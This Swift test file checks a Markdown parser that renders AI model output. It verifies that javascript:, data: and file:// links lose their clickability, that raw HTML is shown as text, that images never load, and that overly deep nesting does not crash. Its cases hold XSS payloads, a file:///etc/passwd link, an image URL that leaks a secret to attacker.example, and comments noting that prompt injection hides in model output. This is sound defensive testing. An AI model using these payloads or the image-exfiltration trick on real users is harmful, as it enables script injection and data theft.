import Foundation
import Testing

@testable import ToolAgent

/// 内容来自模型，而模型读到的是服务器上的文件和网页：它写出什么都不能信。
/// 这些用例对照 Web 的 `AppleMarkdown.test.ts` 里"links"与"hostile content"两组，外加 iOS 更严的一条：只放行 https。
struct MarkdownHostileTests {
    private func parse(_ source: String) -> [MarkdownBlock] {
        MarkdownParser.parse(source)
    }

    /// text 把整棵树里能看到的文字按顺序拼起来，用来断言"原文以文字的形式还在"。
    private func text(_ blocks: [MarkdownBlock]) -> String {
        blocks.map { block in
            switch block {
            case .paragraph(let inlines), .heading(_, let inlines): inlines.plainText
            case .code(let code): code
            case .quote(let inner): text(inner)
            case .list(_, let items): items.map(text).joined(separator: "\n")
            case .table(let table): (table.header + table.rows.flatMap { $0 }).map(\.plainText).joined(separator: " ")
            case .rule: ""
            }
        }.joined(separator: "\n")
    }

    /// links 收集整棵树里所有可点的地址。
    private func links(_ blocks: [MarkdownBlock]) -> [URL] {
        func inline(_ inlines: [MarkdownInline]) -> [URL] {
            inlines.flatMap { item -> [URL] in
                switch item {
                case .link(let inner, let url): [url] + inline(inner)
                case .strong(let inner), .emphasis(let inner), .strikethrough(let inner): inline(inner)
                case .text, .code, .lineBreak: []
                }
            }
        }
        return blocks.flatMap { block -> [URL] in
            switch block {
            case .paragraph(let inlines), .heading(_, let inlines): inline(inlines)
            case .quote(let inner): links(inner)
            case .list(_, let items): items.flatMap(links)
            case .table(let table): (table.header + table.rows.flatMap { $0 }).flatMap(inline)
            case .code, .rule: []
            }
        }
    }

    // MARK: 链接

    @Test("网页链接可点，大小写不拘")
    func opensAWebLink() {
        #expect(links(parse("[官网](https://example.com \"首页\")")) == [URL(string: "https://example.com")!])
        #expect(links(parse("[官网](HTTPS://EXAMPLE.COM/a)")).count == 1)
        #expect(links(parse("<https://example.com/x>")) == [URL(string: "https://example.com/x")!])
    }

    @Test(
        "没有可点的地址时只留下文字：用户读得到模型想说什么，只是点不出去",
        arguments: [
            "javascript:alert(1)", "JaVaScRiPt:alert(1)", "  javascript:alert(1)", "java&#115;cript:alert(1)",
            "vbscript:msgbox(1)", "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==", "file:///etc/passwd",
            "/api/threads", "../secret", "//attacker.example/x", "#anchor",
            // Web 放行、iOS 不放行的两种：明文的 http，和会拉起邮件应用的 mailto。
            "http://example.com", "mailto:a@example.com",
            // 没有主机名的 https 不是网址。
            "https://", "https:///etc/passwd",
        ])
    func leavesNoClickableAddress(target: String) {
        let blocks = parse("[点我](<\(target)>)")
        #expect(links(blocks).isEmpty)
        #expect(blocks == [.paragraph([.text("点我")])])
    }

    // MARK: 原始 HTML

    @Test(
        "原始 HTML 显示成文字，绝不成为元素：提示注入常藏在这里，显示出来用户也看得见",
        arguments: [
            "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
            "<iframe src=\"https://example.com\"></iframe>",
            "<a href=\"javascript:alert(1)\">x</a>", "<b onclick=\"alert(1)\">x</b>",
            "<style>body{display:none}</style>",
            "<svg onload=alert(1)>", "<form action=\"https://example.com\"><input name=x></form>",
            "<math><mtext><script>alert(1)</script></mtext></math>",
            "<div class=\"x\" style=\"position:fixed\">overlay</div>",
        ])
    func showsRawHTMLAsText(html: String) {
        let blocks = parse("前文\n\n\(html)\n\n后文")
        #expect(text(blocks).contains(html))
        #expect(links(blocks).isEmpty)
    }

    @Test("夹在句子里的同样的标签也只是文字")
    func neutralisesInlineHTMLToo() {
        let blocks = parse("行内 <img src=x onerror=alert(1)> 和 <script>alert(1)</script> 混在一起")
        #expect(
            blocks == [.paragraph([.text("行内 <img src=x onerror=alert(1)> 和 <script>alert(1)</script> 混在一起")])])
    }

    @Test("图片根本不加载：它的地址可以是把读到的机密发出去的地方，树里只留替代文字")
    func doesNotKeepImages() {
        let blocks = parse("![一张图](https://attacker.example/pixel.png?secret=1)")
        #expect(blocks == [.paragraph([.text("一张图")])])
        #expect(!text(blocks).contains("attacker.example"))
        #expect(parse("![](https://attacker.example/p.png)") == [.paragraph([.text("图片")])])
    }

    @Test("链接的标题与代码块的信息串里藏的东西，到不了树里")
    func titlesAndInfoStringsGoNowhere() {
        let blocks = parse("```\"><b class=x>\nx\n```\n\n[x](https://example.com \"\\\" class=x\")")
        #expect(blocks == [.code("x"), .paragraph([.link([.text("x")], URL(string: "https://example.com")!)])])
    }

    // MARK: 嵌套过深

    /// deep 是实测会让 swift-markdown 栈溢出的几种写法（见 `MarkdownNesting`），各取一个远超上限的层数。
    private static let deepSources: [(String, String)] = [
        ("引用", String(repeating: "> ", count: 5000) + "x"),
        ("引用不带空格", String(repeating: ">", count: 5000) + "x"),
        ("缩进的列表", (0..<2000).map { String(repeating: "  ", count: $0) + "- x" }.joined(separator: "\n")),
        ("同一行的列表标记", String(repeating: "- ", count: 5000) + "x"),
        ("引用套列表", String(repeating: "> - ", count: 3000) + "x"),
        ("强调", String(repeating: "*a ", count: 5000) + "x" + String(repeating: "*", count: 5000)),
        ("加粗", String(repeating: "**a ", count: 5000) + "x" + String(repeating: "**", count: 5000)),
        ("图片", String(repeating: "![a ", count: 5000) + "x" + String(repeating: "](u)", count: 5000)),
    ]

    @Test("嵌套深得会让解析库栈溢出的原文，整条当一段纯文本，不崩溃")
    func showsTooDeepContentAsPlainText() {
        for (name, source) in Self.deepSources {
            #expect(parse(source) == [.paragraph([.text(source)])], "\(name)")
        }
    }
}
